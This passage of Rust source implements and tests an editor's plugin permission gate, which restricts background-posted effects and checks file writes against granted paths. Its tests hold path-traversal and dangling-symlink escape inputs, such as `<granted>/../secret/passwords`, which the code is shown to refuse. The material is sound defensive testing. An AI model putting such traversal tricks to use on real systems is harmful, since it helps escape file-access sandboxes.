            | NativeEffect::SetLocalOption { spec }
            | NativeEffect::SetGlobalOption { spec } => gate.check_set_option(spec),
            NativeEffect::SpawnTerminal { cmd_line, env, .. } => {
                gate.check_terminal(cmd_line.as_deref(), env)
            }
            NativeEffect::TerminalInput(_) => gate.check_terminal_input(),
            _ => Ok(()),
        }
    }

    /// Hold a POSTED batch to the effects a posting plugin may send.
    ///
    /// A returned effect answers something the user just did; a posted one
    /// (`host-services.post-effects`, from the events seam) can arrive at any
    /// moment, with nothing asked for. So the posted path does not get the
    /// returned path's whole vocabulary — quitting the editor, opening an
    /// external URI, invoking a command, setting an option or spawning a
    /// terminal unprompted are not a background job's to do. What it may send
    /// is what writing a job's result needs, and nothing else:
    ///
    /// - `apply-edit` — the result, into a buffer;
    /// - `write-to-file` — the same into a file, still under `fs:write`
    ///   ([`Self::authorize`] runs first). Never with a `cut`: the cut is
    ///   taken from "the buffer the action ran in", and a post ran in none,
    ///   so it would land in whatever buffer has focus when it arrives;
    /// - `track-range` / `untrack-range` — following where the result went,
    ///   in the plugin's own range space;
    /// - `open-synthetic-buffer` — the buffer a result goes to when there is
    ///   nowhere else (`*org-babel*`);
    /// - `echo` — telling the user it finished, or why it did not;
    /// - `open-buffer` / `open-external-uri` — showing the file the job made
    ///   (an export's HTML or PDF), only for a path inside the plugin's own
    ///   `fs` grants, so it opens nothing the plugin could not already read.
    ///   See [`Self::posted_open`] and [`Self::posted_external`];
    /// - `confirm` — asking once before work only the job could size (export
    ///   counts the code blocks it would run after parsing). Its yes-action
    ///   has passed the command gate already, as a returned confirm's does.
    ///   It is the one entry that can catch keys: a dialog raised while the
    ///   user types takes the next key, so a plugin should post it only as
    ///   the direct answer to a chord the user just pressed;
    /// - `form-settled` — finishing a submit that reported `pending`, for a
    ///   form [`FormScope`] lets the plugin settle.
    ///
    /// Anything else becomes a warning naming it, and ends the batch: what
    /// followed may presume it happened, as after a denied write.
    /// Widen this only when a consumer needs it, with the reason recorded in
    /// that consumer's slice plan (org babel's for the result set, org
    /// export's for the opens).
    pub fn restrict_posted(&self, effect: NativeEffect) -> NativeEffect {
        self.restrict_posted_batch(effect).0
    }

    fn restrict_posted_batch(&self, effect: NativeEffect) -> (NativeEffect, bool) {
        match effect {
            NativeEffect::Many(parts) => {
                let mut kept = Vec::with_capacity(parts.len());
                for part in parts {
                    let (part, refused) = self.restrict_posted_batch(part);
                    kept.push(part);
                    if refused {
                        return (NativeEffect::Many(kept), true);
                    }
                }
                (NativeEffect::Many(kept), false)
            }
            allowed @ (NativeEffect::None
            | NativeEffect::ApplyEdit { .. }
            | NativeEffect::WriteToFile { cut: None, .. }
            | NativeEffect::TrackRange { .. }
            | NativeEffect::UntrackRange { .. }
            | NativeEffect::OpenSyntheticBuffer { .. }
            | NativeEffect::Echo { .. }
            | NativeEffect::Confirm { .. }
            // How a submit that reported `pending` finishes. `authorize` has
            // already held the buffer to the plugin's own forms.
            | NativeEffect::FormSettled { .. }) => (allowed, false),
            NativeEffect::OpenBuffer { path, force }
            | NativeEffect::OpenBufferAtColumn {
                path,
                column: None,
                force,
            } => self.posted_or_warn(self.posted_open(path, force)),
            NativeEffect::OpenExternalUri { uri } => self.posted_or_warn(self.posted_external(uri)),
            NativeEffect::DisplayBuffer {
                content,
                source,
                placement,
            } => self.posted_or_warn(self.posted_display(*content, source, placement)),
            NativeEffect::ApplyLayout {
                spec,
                target,
                if_unchanged,
            } => self.posted_or_warn(self.posted_layout(*spec, target, if_unchanged)),
            // Rules only say where later opens go, and a plugin reloads them
            // when its files change, from the background.
            NativeEffect::SetPlacementRules { tier, rules, .. } => {
                (self.own_rules(tier, rules), false)
            }
            refused => {
                let name = match &refused {
                    NativeEffect::WriteToFile { cut: Some(_), .. } => {
                        "WriteToFile with a cut".to_string()
                    }
                    other => effect_name(other),
                };
                // `info!`: one-shot and user-actionable, as a denied write is.
                tracing::info!(
                    plugin = %self.plugin,
                    effect = %name,
                    "post-effects refused an effect the posted path does not carry"
                );
                (
                    NativeEffect::Echo {
                        level: EchoLevel::Warn,
                        text: format!(
                            "{}: refused {name} — a plugin may not post it from the background",
                            self.plugin
                        ),
                    },
                    true,
                )
            }
        }
    }
}

impl EffectAuthorizer {
    /// A checked posted effect, or its refusal as a warning that ends the batch.
    fn posted_or_warn(&self, checked: Result<NativeEffect, String>) -> (NativeEffect, bool) {
        match checked {
            Ok(effect) => (effect, false),
            Err(text) => {
                tracing::info!(plugin = %self.plugin, "post-effects: {text}");
                (
                    NativeEffect::Echo {
                        level: EchoLevel::Warn,
                        text,
                    },
                    true,
                )
            }
        }
    }
}

/// The variant name of `effect` (`QuitEditor`), for a refusal. Its `Debug`
/// form starts with it; the payload, which may carry anything, is cut off.
fn effect_name(effect: &NativeEffect) -> String {
    let debug = format!("{effect:?}");
    debug
        .split(|c: char| !c.is_alphanumeric())
        .next()
        .unwrap_or_default()
        .to_string()
}

/// The path a `file://` URI's `rest` (what follows `file://`, starting `/`)
/// names. On Windows a drive path is written `file:///C:/x`, whose `rest`
/// `/C:/x` is no path there, so the slash before the drive is dropped;
/// elsewhere `/C:/x` is a path like any other and is kept.
fn file_uri_path(rest: &str) -> PathBuf {
    PathBuf::from(file_uri_path_text(rest, cfg!(windows)))
}

/// [`file_uri_path`]'s text, for the platform `windows` says.
fn file_uri_path_text(rest: &str, windows: bool) -> &str {
    let bytes = rest.as_bytes();
    let drive = bytes.len() >= 3 && bytes[1].is_ascii_alphabetic() && bytes[2] == b':';
    if windows && drive { &rest[1..] } else { rest }
}

/// The path to compare against a granted prefix.
///
/// Canonicalize the target; if it does not exist, canonicalize the nearest
/// ancestor that DOES and re-attach the unresolved tail. Falls back to the raw
/// path when no ancestor resolves.
///
/// **Walking up all the way, not just one level.** Canonicalizing only the
/// immediate parent covers "the file is new in a directory that exists" and
/// silently fails "the file is new in a directory that is new too" — which is
/// every first write into a subdirectory a plugin owns: org-roam's
/// `daily/YYYY-MM-DD.org` on the day the journal starts, and capture's target
/// under a fresh folder. There the parent does not resolve either, the raw path
/// is used, and it is compared against a CANONICALIZED prefix — so on any
/// system where the grant sits behind a symlink the match fails and the write
/// is denied. macOS makes that the common case rather than the exotic one:
/// `/tmp` and `/var/folders` are both symlinks into `/private`, so a grant over
/// a temporary directory never matched a path this function had given up on.
///
/// The denial was indistinguishable from a capability the user had not granted
/// — the message names the path and says it is outside the granted paths, which
/// is exactly what it says when the grant really is missing.
///
/// Still fails safe: re-attaching an unresolved tail can only ever produce a
/// path at or below a real directory, and `..` inside the tail is normalised
/// away rather than followed, so a tail cannot climb back out of the prefix
/// that was just resolved.
/// Is any part of `path` that does not exist yet a symlink? Walks up from
/// the path itself to the first ancestor that exists; a link met on the way
/// points at something missing, which a write would create.
fn has_dangling_link(path: &Path) -> bool {
    for part in path.ancestors() {
        if part.as_os_str().is_empty() || part.exists() {
            return false;
        }
        if part.symlink_metadata().is_ok() {
            return true;
        }
    }
    false
}

pub(crate) fn resolve_for_compare(path: &Path) -> PathBuf {
    if let Ok(real) = std::fs::canonicalize(path) {
        return real;
    }
    // `.` contributes nothing and `..` pops — normalising rather than joining
    // blindly is what keeps an unresolved tail from escaping the ancestor it
    // was resolved against.
    let apply = |mut base: PathBuf, tail: &Path| {
        for segment in tail.components() {
            match segment {
                std::path::Component::ParentDir => {
                    base.pop();
                }
                std::path::Component::CurDir => {}
                other => base.push(other),
            }
        }
        base
    };
    // Walk by `ancestors`, not by `parent` + `file_name`: `file_name` is
    // `None` for a path ending in `..`, so that walk STOPPED at the first
    // `..` it met and handed back the raw path — and the raw
    // `<grant>/new/../../x` still starts with `<grant>` component for
    // component, so the write was permitted outside the grant.
    for ancestor in path.ancestors().skip(1) {
        if let Ok(real) = std::fs::canonicalize(ancestor)
            && let Ok(tail) = path.strip_prefix(ancestor)
        {
            return apply(real, tail);
        }
    }
    // Nothing resolved at all (a relative path whose every ancestor is
    // missing). Still never the raw path: its `..` segments are applied, so
    // what is compared is where the write would land.
    apply(PathBuf::new(), path)
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used, clippy::panic)]

    use super::*;
    use crate::capability::FsGrant;

    fn grant(prefix: &Path, write: bool) -> CapabilityGrant {
        CapabilityGrant {
            fs: vec![FsGrant {
                prefix: prefix.to_path_buf(),
                write,
            }],
            ..Default::default()
        }
    }

    fn tmp(tag: &str) -> PathBuf {
        static N: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
        let n = N.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        let dir = std::env::temp_dir().join(format!("lattice-xf4-{tag}-{nanos}-{n}"));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// Buffer 3 runs `capture-mode`, which plugin `org` registered.
    #[derive(Debug)]
    struct CaptureInBufferThree;
    impl lattice_mode::ActiveModesQuery for CaptureInBufferThree {
        fn active_on(&self, buffer: lattice_core::BufferId) -> Vec<lattice_mode::ModeId> {
            if buffer.0 == 3 {
                vec![lattice_mode::ModeId::new("capture-mode")]
            } else {
                Vec::new()
            }
        }
    }

    fn form_scope(plugin: &str) -> FormScope {
        let owners: crate::ModeOwnersHandle = Default::default();
        owners
            .lock()
            .unwrap()
            .insert("capture-mode".to_string(), "org".to_string());
        FormScope::new(
            plugin,
            Some(std::sync::Arc::new(CaptureInBufferThree)),
            owners,
        )
    }

    fn settle(buffer: u32) -> NativeEffect {
        NativeEffect::FormSettled {
            buffer: lattice_core::BufferId(buffer),
            outcome: lattice_grammar::FormOutcome::Done,
        }
    }

    /// A plugin settles only a form its own mode runs in; another plugin's,
    /// or one in a buffer none of its modes runs in, is refused, and an
    /// authorizer given no scope refuses every settle.
    #[test]
    fn a_plugin_settles_only_its_own_forms() {
        let org = EffectAuthorizer::new(&CapabilityGrant::default(), "org")
            .with_form_scope(form_scope("org"));
        assert!(matches!(
            org.authorize(settle(3)),
            NativeEffect::FormSettled { .. }
        ));
        assert!(matches!(
            org.authorize(settle(4)),
            NativeEffect::Echo {
                level: EchoLevel::Warn,
                ..
            }
        ));

        let other = EffectAuthorizer::new(&CapabilityGrant::default(), "other")
            .with_form_scope(form_scope("other"));
        assert!(matches!(
            other.authorize(settle(3)),
            NativeEffect::Echo {
                level: EchoLevel::Warn,
                ..
            }
        ));

        let unscoped = EffectAuthorizer::new(&CapabilityGrant::default(), "org");
        assert!(matches!(
            unscoped.authorize(settle(3)),
            NativeEffect::Echo {
                level: EchoLevel::Warn,
                ..
            }
        ));
    }

    /// A pending submit finishes from a background job, so a settle may be
    /// posted.
    #[test]
    fn a_settle_may_be_posted() {
        let org = EffectAuthorizer::new(&CapabilityGrant::default(), "org")
            .with_form_scope(form_scope("org"));
        assert!(matches!(
            org.restrict_posted(settle(3)),
            NativeEffect::FormSettled { .. }
        ));
    }

    fn write_effect(path: &Path) -> NativeEffect {
        NativeEffect::WriteToFile {
            path: path.to_path_buf(),
            anchor: lattice_grammar::FileAnchor::End,
            text: "x\n".to_string(),
            cut: None,
            create_parents: false,
            save: false,
        }
    }

    #[test]
    fn a_path_inside_a_write_grant_is_permitted() {
        let dir = tmp("inside");
        let file = dir.join("archive.org");
        std::fs::write(&file, "").unwrap();

        let auth = EffectAuthorizer::new(&grant(&dir, true), "org");
        assert!(auth.permits_write(&file));
    }

    #[test]
    fn a_path_outside_every_prefix_is_refused() {
        let granted = tmp("outside-granted");
        let other = tmp("outside-other");
        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");
        assert!(!auth.permits_write(&other.join("archive.org")));
    }

    /// A READ grant is not a write grant. `walk_within_grant` accepts either
    /// because a walk only reads; this is the other half of that distinction,
    /// and conflating them would let any plugin that can list a tree write
    /// into it.
    #[test]
    fn a_read_only_grant_does_not_permit_writing() {
        let dir = tmp("readonly");
        let file = dir.join("archive.org");
        std::fs::write(&file, "").unwrap();

        let auth = EffectAuthorizer::new(&grant(&dir, false), "org");
        assert!(!auth.permits_write(&file));
    }

    #[test]
    fn a_plugin_with_no_fs_grant_writes_nothing() {
        let dir = tmp("nogrant");
        let file = dir.join("archive.org");
        std::fs::write(&file, "").unwrap();

        let auth = EffectAuthorizer::new(&CapabilityGrant::default(), "org");
        assert!(!auth.permits_write(&file));
    }

    /// The escape attempt. Without canonicalizing both sides, a path that
    /// *textually* starts with the prefix walks straight out of it.
    #[test]
    fn dotdot_cannot_escape_a_granted_prefix() {
        let base = tmp("escape");
        let granted = base.join("granted");
        let secret = base.join("secret");
        std::fs::create_dir_all(&granted).unwrap();
        std::fs::create_dir_all(&secret).unwrap();
        let target = secret.join("passwords");
        std::fs::write(&target, "").unwrap();

        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");

        let escaping = granted.join("..").join("secret").join("passwords");
        assert!(
            !auth.permits_write(&escaping),
            "`<granted>/../secret/passwords` resolves outside the grant and \
             must be refused — a textual prefix match would have allowed it"
        );
    }

    /// Capture's first run. The file does not exist, so it cannot be
    /// canonicalized; the PARENT is what decides. Without this the whole
    /// create-a-capture-file case would be permanently denied.
    #[test]
    fn a_not_yet_existing_file_is_judged_by_its_parent() {
        let dir = tmp("create");
        let missing = dir.join("capture.org");
        assert!(!missing.exists());

        let auth = EffectAuthorizer::new(&grant(&dir, true), "org");
        assert!(
            auth.permits_write(&missing),
            "a file this write would create must be permitted, or capture is \
             unreachable by construction"
        );
    }

    /// OR.10's first journal entry: the file is new AND so is the directory
    /// holding it, so neither the target nor its parent canonicalizes.
    ///
    /// Judging by the immediate parent alone fell back to the RAW path here and
    /// compared it against a canonicalized prefix — which on macOS never
    /// matches, because `std::env::temp_dir()` is a symlink into `/private`. So
    /// the very first `:org-roam-dailies-today` was denied with a message that
    /// reads exactly like a missing capability, and the second one (after the
    /// directory existed) worked.
    #[test]
    fn a_new_file_under_a_new_directory_is_judged_by_the_nearest_real_ancestor() {
        let dir = tmp("create-deep");
        let missing = dir.join("daily").join("2026-08-30.org");
        assert!(!missing.parent().unwrap().exists());

        let auth = EffectAuthorizer::new(&grant(&dir, true), "org");
        assert!(
            auth.permits_write(&missing),
            "a plugin writing the first file into a subdirectory it owns must \
             be permitted, or the feature is unreachable on its first use"
        );
    }

    /// …and walking up does not become a hole either. The tail is normalised,
    /// so `..` cannot climb back out of the ancestor it resolved against.
    #[test]
    fn an_unresolved_tail_cannot_escape_the_prefix_with_dotdot() {
        let granted = tmp("escape-granted");
        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");
        assert!(
            !auth.permits_write(&granted.join("new").join("..").join("..").join("stolen.org")),
            "a `..` in the unresolved tail must not widen the grant"
        );
    }

    /// …and the parent check does not become a hole: a non-existent file in a
    /// non-granted directory is still refused.
    #[test]
    fn a_not_yet_existing_file_outside_the_grant_is_still_refused() {
        let granted = tmp("create-granted");
        let other = tmp("create-other");
        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");
        assert!(!auth.permits_write(&other.join("capture.org")));
    }

    /// A dangling link inside the grant pointing out of it is refused, as a
    /// link to a file or as a directory on the way to one: the write would
    /// follow it and create what it names.
    #[cfg(unix)]
    #[test]
    fn a_posted_write_through_a_projects_link_does_not_borrow_another_grant() {
        let base = tmp("project-link");
        let root = base.join("proj");
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::create_dir_all(root.join(".lattice")).unwrap();
        let theirs = base.join("config-layouts");
        std::fs::create_dir_all(&theirs).unwrap();
        std::os::unix::fs::symlink(&theirs, root.join(".lattice/layouts")).unwrap();
        let resolver: lattice_core::ProjectResolverHandle = std::sync::Arc::new(
            lattice_core::MarkerResolver::new(vec![".git".to_string()], base.clone()),
        );
        let granted = CapabilityGrant {
            project_fs: vec![crate::capability::ProjectFsGrant {
                within: std::path::PathBuf::from(".lattice/layouts"),
                write: true,
            }],
            projects: crate::capability::ProjectRoots(Some(resolver)),
            ..grant(&theirs, true)
        };
        let auth = EffectAuthorizer::new(&granted, "layout");
        assert!(!auth.permits_write(&root.join(".lattice/layouts/x.toml")));
        assert!(
            auth.permits_write(&theirs.join("x.toml")),
            "by its own name"
        );
    }

    #[cfg(unix)]
    #[test]
    fn a_dangling_link_out_of_the_grant_is_refused() {
        let granted = tmp("dangling-granted");
        let other = tmp("dangling-other");
        std::os::unix::fs::symlink(other.join("init.rs"), granted.join("x")).unwrap();
        std::os::unix::fs::symlink(other.join("missing-dir"), granted.join("d")).unwrap();
        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");
        assert!(!auth.permits_write(&granted.join("x")));
        assert!(!auth.permits_write(&granted.join("d").join("f.org")));
        assert!(
            auth.permits_write(&granted.join("new.org")),
            "a plain new file still is"
        );
    }

    #[test]
    fn a_permitted_effect_passes_through_unchanged() {
        let dir = tmp("passthrough");
        let file = dir.join("a.org");
        std::fs::write(&file, "").unwrap();
        let auth = EffectAuthorizer::new(&grant(&dir, true), "org");

        assert!(matches!(
            auth.authorize(write_effect(&file)),
            NativeEffect::WriteToFile { .. }
        ));
    }

    #[test]
    fn a_denied_effect_becomes_an_echo_naming_the_plugin() {
        let granted = tmp("denied-granted");
        let other = tmp("denied-other");
        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");

        match auth.authorize(write_effect(&other.join("a.org"))) {
            NativeEffect::Echo { level, text } => {
                assert_eq!(level, EchoLevel::Warn);
                assert!(text.contains("org"), "names the plugin: {text}");
                assert!(text.contains("denied"), "{text}");
            }
            other => panic!("expected an Echo, got {other:?}"),
        }
    }

    /// OB.9: `whole` replaces a file's entire text, the most destructive
    /// anchor, and it is checked exactly as an insert is: by the path. Inside
    /// the grant it passes unchanged; outside it is refused.
    #[test]
    fn whole_outside_the_grant_is_refused() {
        let granted = tmp("whole-granted");
        let other = tmp("whole-other");
        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");
        let whole = |path: PathBuf| NativeEffect::WriteToFile {
            path,
            anchor: lattice_grammar::FileAnchor::Whole,
            text: "x\n".to_string(),
            cut: None,
            create_parents: false,
            save: true,
        };
        assert!(matches!(
            auth.authorize(whole(other.join("out.sh"))),
            NativeEffect::Echo {
                level: EchoLevel::Warn,
                ..
            }
        ));
        assert!(matches!(
            auth.authorize(whole(granted.join("out.sh"))),
            NativeEffect::WriteToFile {
                anchor: lattice_grammar::FileAnchor::Whole,
                ..
            }
        ));
    }

    /// A write buried inside a `Many` is checked too. Missing this would be
    /// the entire gate, bypassed by wrapping the effect in a list.
    #[test]
    fn a_write_nested_in_many_is_authorized_too() {
        let granted = tmp("nested-granted");
        let other = tmp("nested-other");
        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");

        let effect = NativeEffect::Many(vec![
            NativeEffect::None,
            NativeEffect::Many(vec![write_effect(&other.join("a.org"))]),
        ]);

        match auth.authorize(effect) {
            NativeEffect::Many(parts) => match &parts[1] {
                NativeEffect::Many(inner) => assert!(
                    matches!(inner[0], NativeEffect::Echo { .. }),
                    "a nested write must be refused, not passed through"
                ),
                other => panic!("expected a nested Many, got {other:?}"),
            },
            other => panic!("expected a Many, got {other:?}"),
        }
    }

    /// CD.3c: a denied write drops what follows it — the effects after a write
    /// presume it happened (capture closes its buffer after filing) — and
    /// keeps what came before it. This reverses the earlier "the rest of a
    /// `Many` survives" rule; see the module doc.
    #[test]
    fn a_denied_write_drops_the_rest_of_its_batch_and_keeps_the_start() {
        let granted = tmp("survive-granted");
        let other = tmp("survive-other");
        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");

        let effect = NativeEffect::Many(vec![
            NativeEffect::CursorMove(lattice_protocol::position::Position::new(1, 0)),
            write_effect(&other.join("a.org")),
            NativeEffect::BufferDelete { force: true },
        ]);

        match auth.authorize(effect) {
            NativeEffect::Many(parts) => {
                assert_eq!(
                    parts.len(),
                    2,
                    "the close after the write is dropped: {parts:?}"
                );
                assert!(
                    matches!(parts[0], NativeEffect::CursorMove(_)),
                    "before: kept"
                );
                assert!(
                    matches!(parts[1], NativeEffect::Echo { .. }),
                    "the denial is said"
                );
            }
            other => panic!("expected a Many, got {other:?}"),
        }
    }

    /// The truncation reaches the enclosing batch too — a write nested one
    /// level down stops its parent's later effects, not only its siblings.
    #[test]
    fn a_nested_denial_truncates_the_enclosing_batch() {
        let granted = tmp("outer-granted");
        let other = tmp("outer-other");
        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");

        let effect = NativeEffect::Many(vec![
            NativeEffect::Many(vec![write_effect(&other.join("a.org"))]),
            NativeEffect::BufferDelete { force: true },
        ]);

        match auth.authorize(effect) {
            NativeEffect::Many(parts) => assert_eq!(parts.len(), 1, "{parts:?}"),
            other => panic!("expected a Many, got {other:?}"),
        }
    }

    /// A permitted write changes nothing about the batch.
    #[test]
    fn a_permitted_write_keeps_the_whole_batch() {
        let granted = tmp("whole-granted");
        let auth = EffectAuthorizer::new(&grant(&granted, true), "org");
        let effect = NativeEffect::Many(vec![
            write_effect(&granted.join("a.org")),
            NativeEffect::BufferDelete { force: true },
        ]);
        match auth.authorize(effect) {
            NativeEffect::Many(parts) => assert_eq!(parts.len(), 2),
            other => panic!("expected a Many, got {other:?}"),
        }
    }

    /// Effects with no path are untouched — the authorizer is about file
    /// writes and must not become a general filter.
    #[test]
    fn effects_without_a_path_are_left_alone() {
        let auth = EffectAuthorizer::new(&CapabilityGrant::default(), "org");
        assert!(matches!(
            auth.authorize(NativeEffect::None),
            NativeEffect::None
        ));
        assert!(matches!(
            auth.authorize(NativeEffect::Declined),
            NativeEffect::Declined
        ));
    }

    /// PMF.6: a refusal names the option that decides where the plugin may
    /// write, so the user knows what to change.
    #[test]
    fn a_refusal_names_the_option_behind_the_grant() {
        let granted = tmp("pmf6-granted");
        let grant = CapabilityGrant {
            fs: vec![crate::capability::FsGrant {
                prefix: granted.clone(),
                write: true,
            }],
            ..CapabilityGrant::default()
        };
        let auth = EffectAuthorizer::new(&grant, "org").with_option_bound(vec![
            crate::capability::OptionBoundGrant {
                option: "org.directory".into(),
                path: Some(granted.clone()),
                from_default: false,
                write: true,
            },
        ]);
        let text = auth.refusal(std::path::Path::new("/elsewhere/x.org"));
        assert!(text.contains("is outside org.directory ("), "{text}");
        assert!(
            text.contains("set org.directory to change where org may write"),
            "{text}"
        );

        let plain = EffectAuthorizer::new(&grant, "org");
        assert!(
            plain
                .refusal(std::path::Path::new("/elsewhere/x.org"))
                .contains("granted paths"),
            "a fixed-path grant keeps the generic wording"
        );
    }

    /// RF.4d: a guest's range ids land in its own space — two plugins using
    /// the same number name different ranges, and neither reaches a native
    /// one (those come from `TrackedRangeId::next`, never the top bit).
    #[test]
    fn a_tracked_range_id_is_moved_into_the_plugins_own_space() {
        let track = |id| NativeEffect::TrackRange {
            target: lattice_core::BufferId(1),
            id: plugin_range_id(UNASSIGNED_RANGE_SPACE, id),
            range: lattice_protocol::position::Range::new(
                lattice_protocol::position::Position::new(0, 0),
                lattice_protocol::position::Position::new(0, 1),
            ),
            element: None,
        };
        let id_of = |e: NativeEffect| match e {
            NativeEffect::TrackRange { id, .. } => id,
            other => panic!("expected TrackRange, got {other:?}"),
        };
        let a = EffectAuthorizer::new(&CapabilityGrant::default(), "a").with_range_space(3);
        let b = EffectAuthorizer::new(&CapabilityGrant::default(), "b").with_range_space(4);
        let (ida, idb) = (id_of(a.authorize(track(1))), id_of(b.authorize(track(1))));
        assert_ne!(ida, idb, "same guest number, different plugins");
        assert_eq!(
            ida,
            plugin_range_id(3, 1),
            "what `document.tracked-range` reads"
        );
        assert_eq!(guest_range_id(ida), 1);
        assert!(ida.0 >> 63 == 1 && TrackedRangeId::next().0 >> 63 == 0);

        let untracked = a.authorize(NativeEffect::Many(vec![NativeEffect::UntrackRange {
            target: lattice_core::BufferId(1),
            id: plugin_range_id(UNASSIGNED_RANGE_SPACE, 1),
        }]));
        assert!(
            matches!(&untracked, NativeEffect::Many(v) if matches!(v[0], NativeEffect::UntrackRange { id, .. } if id == ida)),
            "inside a batch too: {untracked:?}"
        );
    }

    fn echo(text: &str) -> NativeEffect {
        NativeEffect::Echo {
            level: EchoLevel::Info,
            text: text.to_string(),
        }
    }

    /// OB.3a: a posted batch keeps what a background result needs.
    #[test]
    fn a_posted_batch_keeps_what_writing_a_result_needs() {
        let auth = EffectAuthorizer::new(&CapabilityGrant::default(), "org");
        let batch = NativeEffect::Many(vec![
            NativeEffect::TrackRange {
                target: lattice_core::BufferId(1),
                id: plugin_range_id(UNASSIGNED_RANGE_SPACE, 1),
                range: lattice_protocol::position::Range::new(
                    lattice_protocol::position::Position::new(0, 0),
                    lattice_protocol::position::Position::new(0, 1),
                ),
                element: None,
            },
            NativeEffect::OpenSyntheticBuffer {
                name: "*org-babel*".to_string(),
                mode_id: "org-babel-output-mode".to_string(),
                content: Some("4\n".to_string()),
                cursor: None,
                activate_minor: None,
            },
            echo("done"),
        ]);
        let out = auth.restrict_posted(batch);
        assert!(
            matches!(&out, NativeEffect::Many(v) if v.len() == 3
                && matches!(v[0], NativeEffect::TrackRange { .. })
                && matches!(v[1], NativeEffect::OpenSyntheticBuffer { .. })
                && matches!(&v[2], NativeEffect::Echo { level: EchoLevel::Info, text } if text == "done")),
            "{out:?}"
        );
    }

    /// Review: a posted `write-to-file` with a `cut` would delete from the
    /// buffer focused when the post lands, which the job never saw. Refused,
    /// and the batch ends there; the same write without one passes.
    #[test]
    fn a_posted_write_with_a_cut_is_refused() {
        let auth = EffectAuthorizer::new(&CapabilityGrant::default(), "org");
        let write = |cut| NativeEffect::WriteToFile {
            path: std::path::PathBuf::from("/tmp/out.sh"),
            anchor: lattice_grammar::effect::FileAnchor::End,
            text: "echo\n".to_string(),
            cut,
            create_parents: false,
            save: false,
        };
        let cut = Some(lattice_protocol::position::Range::new(
            lattice_protocol::position::Position::new(0, 0),
            lattice_protocol::position::Position::new(3, 0),
        ));
        let out = auth.restrict_posted(NativeEffect::Many(vec![write(cut), echo("after")]));
        assert!(
            matches!(&out, NativeEffect::Many(v) if v.len() == 1
                && matches!(&v[0], NativeEffect::Echo { level: EchoLevel::Warn, text }
                    if text.contains("WriteToFile with a cut"))),
            "{out:?}"
        );
        assert!(matches!(
            auth.restrict_posted(write(None)),
            NativeEffect::WriteToFile { cut: None, .. }
        ));
    }

    /// OB.3a: anything else is refused by name, and ends the batch.
    #[test]
    fn a_posted_quit_is_refused_by_name_and_ends_the_batch() {
        let auth = EffectAuthorizer::new(&CapabilityGrant::default(), "org");
        let out = auth.restrict_posted(NativeEffect::Many(vec![
            echo("before"),
            NativeEffect::QuitEditor {
                force: true,
                scope: lattice_grammar::QuitScope::All,
            },
            echo("after"),
        ]));
        let NativeEffect::Many(parts) = out else {
            panic!("a batch: {out:?}");
        };
        assert_eq!(
            parts.len(),
            2,
            "what follows a refusal is dropped: {parts:?}"
        );
        assert!(
            matches!(&parts[0], NativeEffect::Echo { level: EchoLevel::Info, text } if text == "before"),
            "what came before stays: {parts:?}"
        );
        let NativeEffect::Echo {
            level: EchoLevel::Warn,
            text,
        } = &parts[1]
        else {
            panic!("a warning: {parts:?}");
        };
        assert!(text.starts_with("org: refused QuitEditor"), "{text}");
    }

    /// The warning a refused post left, the batch having ended there.
    fn refused_text(out: &NativeEffect) -> String {
        match out {
            NativeEffect::Echo {
                level: EchoLevel::Warn,
                text,
            } => text.clone(),
            other => panic!("a warning, not the effect: {other:?}"),
        }
    }

    /// A posted open of a file inside the plugin's grant becomes the
    /// host-applied open, the one a post's host-side drain carries out. A read
    /// grant is enough: the plugin could already read what it opens.
    #[test]
    fn a_posted_open_inside_the_grant_becomes_the_host_applied_open() {
        let dir = tmp("posted-open");
        let html = dir.join("notes.html");
        for write in [true, false] {
            let auth = EffectAuthorizer::new(&grant(&dir, write), "org");
            let out = auth.restrict_posted(NativeEffect::OpenBuffer {
                path: Some(html.clone()),
                force: false,
            });
            assert!(
                matches!(&out, NativeEffect::OpenBufferAtColumn { path: Some(p), column: None, force: false } if *p == html),
                "write grant {write}: {out:?}"
            );
        }
    }

    /// Outside every grant the open is refused with the path named, and the
    /// rest of the batch is dropped.
    #[test]
    fn a_posted_open_outside_the_grant_is_refused_and_ends_the_batch() {
        let dir = tmp("posted-open-in");
        let other = tmp("posted-open-out");
        let auth = EffectAuthorizer::new(&grant(&dir, true), "org");
        let out = auth.restrict_posted(NativeEffect::Many(vec![
            NativeEffect::OpenBuffer {
                path: Some(other.join("secret.txt")),
                force: false,
            },
            echo("after"),
        ]));
        let NativeEffect::Many(parts) = out else {
            panic!("a batch: {out:?}");
        };
        assert_eq!(parts.len(), 1, "{parts:?}");
        let text = refused_text(&parts[0]);
        assert!(
            text.contains("open denied") && text.contains("secret.txt"),
            "{text}"
        );
    }

    /// A posted `display-buffer` of a file is held to the open's rules: kept
    /// inside the grant, refused outside it naming the file, and refused for
    /// a relative path. A synthetic one is the plugin's own buffer, kept.
    #[test]
    fn a_posted_display_is_checked_as_an_open_is() {
        use lattice_core::ui::display::{DisplayContent, DisplaySource, Placement};
        use lattice_core::ui::pane::SplitOrientation;
        let dir = tmp("posted-display-in");
        let other = tmp("posted-display-out");
        let auth = EffectAuthorizer::new(&grant(&dir, true), "org");
        let display = |content| NativeEffect::DisplayBuffer {
            content: Box::new(content),
            source: DisplaySource::new("plugin"),
            placement: Placement::Split {
                orientation: SplitOrientation::Vertical,
            },
        };
        let inside = dir.join("notes.html");
        let out = auth.restrict_posted(display(DisplayContent::File(inside.clone())));
        assert!(
            matches!(&out, NativeEffect::DisplayBuffer { content, .. }
                if matches!(content.as_ref(), DisplayContent::File(p) if *p == inside)),
            "{out:?}"
        );
        let text = refused_text(
            &auth.restrict_posted(display(DisplayContent::File(other.join("secret.txt")))),
        );
        assert!(
